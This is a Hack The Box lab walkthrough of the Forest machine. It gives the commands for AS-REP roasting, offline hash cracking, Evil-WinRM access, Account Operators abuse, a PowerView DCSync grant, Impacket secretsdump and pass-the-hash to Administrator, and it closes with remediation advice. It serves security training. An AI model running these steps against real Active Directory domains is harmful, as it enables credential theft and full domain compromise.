# Forest — Hack The Box Walkthrough

A walkthrough of the **Forest** machine on Hack The Box, covering Windows Active Directory reconnaissance, LDAP and SMB enumeration, AS-REP roasting, offline password recovery, WinRM access, BloodHound analysis, abuse of the Account Operators group, and DCSync privilege escalation.

The initial Nmap scan identifies a Windows domain controller exposing common Active Directory services. LDAP and enum4linux enumeration reveal the `htb.local` domain, its users and groups, and an account that does not require Kerberos pre-authentication. This enables an AS-REP roasting attack: the account's AS-REP response can be retrieved and audited offline. The recovered credential is used to establish an Evil-WinRM session as `svc-alfresco`.

BloodHound analysis shows that `svc-alfresco` belongs to the `Service Accounts` group, which is nested into `Privileged IT Accounts` and `Account Operators`. The walkthrough uses the permissions available to Account Operators to create a new domain user, add that user to `Exchange Windows Permissions`, and grant the new identity DCSync rights over the domain naming context. Impacket `secretsdump` is then used to retrieve domain credential hashes. The Administrator NTLM hash is used for pass-the-hash authentication, resulting in an elevated session and access to the root flag.

> **Disclaimer:** This walkthrough is for the intentionally vulnerable Hack The Box lab only. Perform testing only against systems you own or have explicit permission to assess. Target addresses, usernames, passwords, hashes and flags are lab-specific. Sensitive values are represented by placeholders in command examples.

## Machine Information

| Property | Details |
|---|---|
| Platform | Hack The Box |
| Machine | Forest |
| Difficulty | Easy |
| Operating System | Windows Server 2016 |
| Domain | `htb.local` |
| Domain Controller | `FOREST` |
| Primary Services | DNS, Kerberos, LDAP, RPC, SMB, WinRM, Exchange-related services |
| Initial Access | AS-REP roasting |
| Initial User | `svc-alfresco` |
| Privilege Escalation | Account Operators abuse and DCSync |
| Tools | Nmap, LDAP utilities, enum4linux, Impacket, Hashcat, SMB/WinRM tools, BloodHound, PowerView |
| Final Technique | DCSync + Pass-the-Hash |
| Final Access | Administrator |

## Scope

The assessment covers network service discovery, LDAP enumeration, domain group and user enumeration, AS-REP roasting, offline password auditing, SMB enumeration, WinRM access, user and root flag retrieval, BloodHound relationship analysis, Account Operators abuse, domain user creation, group membership modification, DCSync permission assignment, NTLM hash extraction, and pass-the-hash authentication.

## Objectives

- Identify exposed services and the Active Directory domain.
- Enumerate LDAP objects, domain users and group memberships.
- Identify accounts that do not require Kerberos pre-authentication.
- Retrieve and audit an AS-REP response offline.
- Authenticate as `svc-alfresco` and establish a WinRM session.
- Retrieve the user flag.
- Collect and analyse domain relationships with BloodHound.
- Understand the privilege path through Account Operators.
- Create a domain account using the available delegated permissions.
- Add the account to `Exchange Windows Permissions`.
- Grant DCSync rights over the domain naming context.
- Extract domain credential hashes with Impacket.
- Authenticate as Administrator using the recovered NTLM hash.
- Retrieve the root flag.

## Skills & Tools

`Nmap` · `LDAP` · `enum4linux` · `Impacket GetNPUsers` · `AS-REP Roasting` · `Hashcat` · `SMB` · `Evil-WinRM` · `BloodHound` · `PowerView` · `Active Directory ACLs` · `Account Operators` · `Exchange Windows Permissions` · `DCSync` · `Impacket secretsdump` · `NTLM` · `Pass-the-Hash`

## Attack Path

```text
Nmap reconnaissance
        |
        v
LDAP and enum4linux enumeration
        |
        v
Identify AS-REP roastable domain account
        |
        v
Retrieve AS-REP response
        |
        v
Offline password audit with Hashcat
        |
        v
WinRM access as svc-alfresco
        |
        v
Retrieve user.txt
        |
        v
BloodHound group and ACL analysis
        |
        v
svc-alfresco -> Service Accounts
        |
        v
Privileged IT Accounts -> Account Operators
        |
        v
Create a new domain user
        |
        v
Add new user to Exchange Windows Permissions
        |
        v
Grant DCSync rights on the domain naming context
        |
        v
Impacket secretsdump
        |
        v
Recover Administrator NTLM hash
        |
        v
Pass-the-Hash authentication
        |
        v
Administrator access and root.txt
```

## Walkthrough

### 1. Network Reconnaissance

Start with a full TCP port scan and service/version detection:

```bash
nmap -p- -T4 -A <TARGET_IP>
```

The scan identifies a Windows domain controller and exposes the services used throughout the assessment, including DNS, Kerberos, LDAP, SMB, RPC and WinRM. The service output provides the initial domain and host information.

![Forest evidence 01 — Nmap service and version scan](assets/forest-stage-01.png)

### 2. LDAP Enumeration

Enumerate LDAP objects to identify the domain naming context, users and other directory information. The source walkthrough uses an LDAP query against the domain controller:

```bash
ldapsearch -x -H ldap://<TARGET_IP> \
  -b "DC=htb,DC=local"
```

Review the returned directory objects for account names and attributes relevant to authentication. The screenshot shows LDAP enumeration output, including domain accounts and computer/service-related objects.

![Forest evidence 02 — LDAP enumeration](assets/forest-stage-02.png)

### 3. Enum4linux Enumeration

Use enum4linux to collect additional domain and SMB information:

```bash
enum4linux -a <TARGET_IP>
```

The output provides domain group membership and user information. The screenshot includes group membership details for groups such as `Domain Users`, `Domain Admins`, `Exchange Servers`, `Service Accounts` and `Account Operators`.

![Forest evidence 03 — enum4linux group and user enumeration](assets/forest-stage-03.png)

## AS-REP Roasting and Initial Access

### 4. Identify AS-REP Roastable Accounts

AS-REP roasting targets accounts with Kerberos pre-authentication disabled. Use Impacket `GetNPUsers` with an enumerated username list:

```bash
impacket-GetNPUsers htb.local/ \
  -usersfile users.txt \
  -dc-ip <TARGET_IP> \
  -no-pass
```

A valid response indicates that the account can be requested without first proving knowledge of its password. The source screenshot shows the AS-REP output and the hash material returned for offline auditing.

![Forest evidence 04 — AS-REP roasting result](assets/forest-stage-04.png)

### 5. Audit the AS-REP Hash

Save the returned AS-REP hash to a file and audit it offline with Hashcat:

```bash
hashcat -m 18200 <ASREP_HASH_FILE> <WORDLIST>
```

The report shows the cracking process and the recovered account credential. The password is not reproduced here; use a placeholder in shared documentation and rotate the credential in any real environment where it may have been exposed.

![Forest evidence 05 — Offline AS-REP hash audit](assets/forest-stage-05.png)

### 6. SMB Enumeration

Use the recovered `svc-alfresco` credentials to enumerate SMB:

```bash
smbclient -L //<TARGET_IP>/ \
  -U 'svc-alfresco'
```

Alternatively, inspect share permissions with an SMB enumeration tool. The screenshot records the SMB enumeration results and confirms the host/domain context.

![Forest evidence 06 — SMB enumeration](assets/forest-stage-06.png)

### 7. Establish an Initial WinRM Session

Use the recovered credentials to connect to the Windows host through Evil-WinRM:

```bash
evil-winrm -i <TARGET_IP> \
  -u 'svc-alfresco' \
  -p '<SVC_ALFRESCO_PASSWORD>'
```

Verify the current identity:

```powershell
whoami
```

The screenshot confirms an interactive PowerShell session as `htb\svc-alfresco`.

![Forest evidence 07 — Initial Evil-WinRM session](assets/forest-stage-07.png)

### 8. Retrieve the User Flag

Navigate to the service account's Desktop:

```powershell
cd C:\Users\svc-alfresco\Desktop
dir
type user.txt
```

The screenshot confirms that `user.txt` is present and shows its retrieval. The flag value is not repeated in this README.

![Forest evidence 08 — User flag retrieval](assets/forest-stage-08.png)

## BloodHound and Active Directory Privilege Escalation

### 9. Analyse the BloodHound Graph

Collect domain relationship data and import it into BloodHound. The graph in the source document shows that `svc-alfresco` is a member of `Service Accounts`, which is nested into `Privileged IT Accounts` and `Account Operators`.

This group-membership path is important because Account Operators has delegated account-management permissions in the domain. Those permissions can be abused to create or manage accounts and, in this lab, establish a route to DCSync.

![Forest evidence 09 — BloodHound group relationship graph](assets/forest-stage-09.png)

### 10. Upload PowerView

The walkthrough uploads `PowerView.ps1` to the active WinRM session. In the source environment, the file is transferred from the attacking machine to the user's Documents directory.

Example Evil-WinRM upload syntax:

```text
upload <LOCAL_PATH>/PowerView.ps1
```

Confirm that the file is present:

```powershell
Get-ChildItem
```

PowerView provides Active Directory enumeration and ACL-management functions used in the following stages.

![Forest evidence 10 — Uploading PowerView.ps1](assets/forest-stage-10.png)

### 11. Create a New Domain User

The source walkthrough creates a new domain account named `aleksa`. The original document shows the account being created successfully from the WinRM session.

For documentation, the command is shown with a placeholder password:

```powershell
net user aleksa '<NEW_PASSWORD>' /add /domain
```

Use a unique, temporary password in the authorised lab. Do not reuse or publish the password shown in the original evidence.

![Forest evidence 11 — Creating the new domain user](assets/forest-stage-11.png)

### 12. Verify the New Domain Account

List domain accounts and confirm that the new user exists:

```powershell
net user /domain
```

The screenshot shows the domain account list, including the newly created `aleksa` account.

![Forest evidence 12 — Verifying the new domain account](assets/forest-stage-12.png)

### 13. Add the New User to Exchange Windows Permissions

The walkthrough adds the new account to the `Exchange Windows Permissions` group:

```powershell
net group "Exchange Windows Permissions" aleksa /add /domain
```

The screenshot confirms that the group-membership operation completed successfully. This group is relevant to the subsequent delegated directory permissions used in the DCSync path.

![Forest evidence 13 — Adding the account to Exchange Windows Permissions](assets/forest-stage-13.png)

### 14. Verify the Account and Group Membership

Review the newly created account:

```powershell
net user aleksa /domain
```

The screenshot shows the account details and confirms membership in `Exchange Windows Permissions` and `Domain Users`.

![Forest evidence 14 — New user details and group membership](assets/forest-stage-14.png)

### 15. Load PowerView

Import the PowerView script into the current PowerShell session:

```powershell
. .\PowerView.ps1
```

The screenshot confirms that the script has been loaded and the prompt is ready for the next operation.

![Forest evidence 15 — Loading PowerView](assets/forest-stage-15.png)

### 16. Review the DCSync Permission Function

The source document includes the PowerView help reference for `Add-DomainObjectAcl`. This function can modify an Active Directory object's access-control list. DCSync rights correspond to directory replication permissions on the domain naming context.

The relevant permission names are:

- `DS-Replication-Get-Changes`
- `DS-Replication-Get-Changes-All`

In a real environment, these rights should be tightly restricted to approved directory replication identities and domain controllers.

![Forest evidence 16 — PowerView Add-DomainObjectAcl help reference](assets/forest-stage-16.png)

### 17. Grant DCSync Rights

The report grants the newly created account DCSync rights over the domain naming context using PowerView. The target identity is the domain root object:

```powershell
Add-DomainObjectAcl `
  -TargetIdentity "DC=htb,DC=local" `
  -PrincipalIdentity "aleksa" `
  -Rights DCSync
```

This changes the domain object's ACL to grant the principal the directory replication rights required for DCSync. The source screenshot records the permission-granting operation.

![Forest evidence 17 — Granting DCSync privileges](assets/forest-stage-17.png)

## Domain Hash Extraction and Administrator Access

### 18. Dump Domain Credential Hashes

Use Impacket `secretsdump` with the account that has been granted DCSync rights:

```bash
impacket-secretsdump \
  'htb.local/aleksa:<NEW_PASSWORD>@<TARGET_IP>'
```

The output contains domain account credential material. Identify the Administrator NTLM hash and keep it private. The source screenshot shows the domain hash-dumping output; hashes are not reproduced in this README.

![Forest evidence 18 — Impacket secretsdump output](assets/forest-stage-18.png)

### 19. Authenticate with Pass-the-Hash

Use the recovered Administrator NTLM hash to authenticate through Evil-WinRM:

```bash
evil-winrm -i <TARGET_IP> \
  -u 'Administrator' \
  -H '<ADMINISTRATOR_NTLM_HASH>'
```

Verify the identity:

```powershell
whoami
```

The final screenshot shows a successful Administrator session and the root flag retrieval.

![Forest evidence 19 — Administrator pass-the-hash and root flag](assets/forest-stage-19.png)

### 20. Retrieve the Root Flag

Navigate to the Administrator Desktop:

```powershell
cd C:\Users\Administrator\Desktop
dir
type root.txt
```

The final evidence confirms access to the Administrator Desktop and successful retrieval of `root.txt`. The flag value is not repeated here.

## Key Technical Findings

| Finding | Severity | Impact |
|---|---|---|
| LDAP and SMB expose domain information | Medium | Enables user, group and service enumeration |
| Kerberos pre-authentication disabled for an account | High | Enables AS-REP roasting and offline password auditing |
| Weak/recoverable service-account password | High | Enables initial authenticated access |
| `svc-alfresco` is nested in privileged domain groups | Critical | Creates an account-management privilege path |
| Account Operators delegated permissions | High | Allows management of selected domain accounts and groups |
| New user can be added to Exchange Windows Permissions | High | Establishes a principal for the later ACL abuse path |
| DCSync rights granted to a non-administrative account | Critical | Enables extraction of domain credential hashes |
| Administrator NTLM hash recovered | Critical | Enables pass-the-hash authentication |
| Administrator access obtained | Critical | Demonstrates full domain compromise |

## Remediation Recommendations

- Require Kerberos pre-authentication for all accounts unless a documented exception is necessary.
- Audit accounts with the `DONT_REQ_PREAUTH` flag and remove it where possible.
- Enforce long, unique passwords for service accounts and use managed service accounts where appropriate.
- Monitor AS-REP roasting indicators and unusual Kerberos AS-REQ activity.
- Restrict LDAP and SMB information disclosure to the minimum required.
- Review nested group memberships, especially `Account Operators`, `Exchange Windows Permissions` and other delegated administrative groups.
- Remove unnecessary users from Account Operators and other privileged groups.
- Apply least-privilege delegation to account-management groups.
- Restrict who can create domain users and modify privileged group memberships.
- Review ACLs on the domain naming context and other sensitive Active Directory objects.
- Ensure only approved identities have `DS-Replication-Get-Changes` and `DS-Replication-Get-Changes-All`.
- Monitor changes to directory replication permissions and privileged group membership.
- Alert on unexpected account creation and additions to `Exchange Windows Permissions`.
- Protect PowerView and other administrative tooling through application controls and monitoring.
- Rotate credentials and invalidate exposed hashes after suspected compromise.
- Reduce NTLM use where feasible and monitor pass-the-hash authentication.
- Protect domain controllers and regularly audit privileged access paths with BloodHound or equivalent tooling.

## References

- [Hack The Box](https://www.hackthebox.com/)
- [Nmap Reference Guide](https://nmap.org/book/man.html)
- [Impacket](https://github.com/fortra/impacket)
- [Hashcat](https://hashcat.net/hashcat/)
- [BloodHound](https://github.com/SpecterOps/BloodHound)
- [PowerView — PowerSploit](https://github.com/PowerShellMafia/PowerSploit)
- [Microsoft — Active Directory Security Best Practices](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/plan/security-best-practices/)
- [MITRE ATT&CK — Steal or Forge Kerberos Tickets: AS-REP Roasting](https://attack.mitre.org/techniques/T1558/004/)
- [MITRE ATT&CK — OS Credential Dumping: DCSync](https://attack.mitre.org/techniques/T1003/006/)
- [MITRE ATT&CK — Pass the Hash](https://attack.mitre.org/techniques/T1550/002/)

---

*All 19 screenshots are embedded directly in this README using standard Markdown image syntax. Images are stored in `assets/` and preserve their original DOCX order: Nmap scan; LDAP enumeration; enum4linux group enumeration; AS-REP roasting; hash cracking; SMB enumeration; initial svc-alfresco WinRM shell; user flag; BloodHound group relationship graph; PowerView upload; new domain user creation; domain user listing; Exchange Windows Permissions group addition; new user details; PowerView import; Add-DomainObjectAcl help reference; DCSync permission grant; secretsdump hash output; and final Administrator pass-the-hash/root flag evidence. Passwords, hashes and flag values are not repeated in this README.*
